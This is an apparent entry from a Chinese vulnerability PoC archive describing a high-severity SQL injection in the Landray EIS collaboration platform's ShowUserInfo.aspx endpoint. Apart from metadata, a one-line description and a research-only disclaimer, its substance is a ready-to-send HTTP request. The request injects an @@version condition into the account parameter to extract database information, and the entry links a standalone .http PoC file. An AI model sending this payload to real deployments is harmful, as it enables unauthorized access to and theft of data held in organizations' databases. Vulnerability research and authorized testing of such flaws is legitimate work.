---
title: 蓝凌EIS /third/DingTalk/Demo/ShowUserInfo.aspx sql注入
cve: ''
severity: 高危
type: SQL注入
vendor: landray
product: 蓝凌EIS智慧协同平台
published: '2023-10-26'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/5d8cddd7-9cde-42ab-a483-34a2b2c275b3
biupoc_url: https://poc.biu.life/ti/GJXlHQRw2MPttvNa2GSPFXNB1amo1SFtTTe0dmhMbVraoI6xMqfv-fbBme4LYpdLiB6AJqfJbTBAM0z8YL8BcxyzCZz03no9LKBJojK8IK0wGzs
references:
- https://stack.chaitin.com/vuldb/detail/5d8cddd7-9cde-42ab-a483-34a2b2c275b3
---

# 蓝凌EIS /third/DingTalk/Demo/ShowUserInfo.aspx sql注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GJXlHQRw2MPttvNa2GSPFXNB1amo1SFtTTe0dmhMbVraoI6xMqfv-fbBme4LYpdLiB6AJqfJbTBAM0z8YL8BcxyzCZz03no9LKBJojK8IK0wGzs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：蓝凌EIS智慧协同平台
- **收录日期**：2023-10-26
- **PoC 状态**：Public

## 描述

蓝凌EIS /third/DingTalk/Demo/ShowUserInfo.aspx sql注入，攻击者可以获取数据库信息

## PoC

```http
GET /third/DingTalk/Demo/ShowUserInfo.aspx?account=1'%20and%201=@@version--+ HTTP/1.1
```

独立文件：[`pocs/2023/2023_蓝凌eis-third-dingtalk-demo-showuserinfo-aspx-sql注入.http`](../../pocs/2023/2023_蓝凌eis-third-dingtalk-demo-showuserinfo-aspx-sql注入.http)


## 参考链接

- https://stack.chaitin.com/vuldb/detail/5d8cddd7-9cde-42ab-a483-34a2b2c275b3
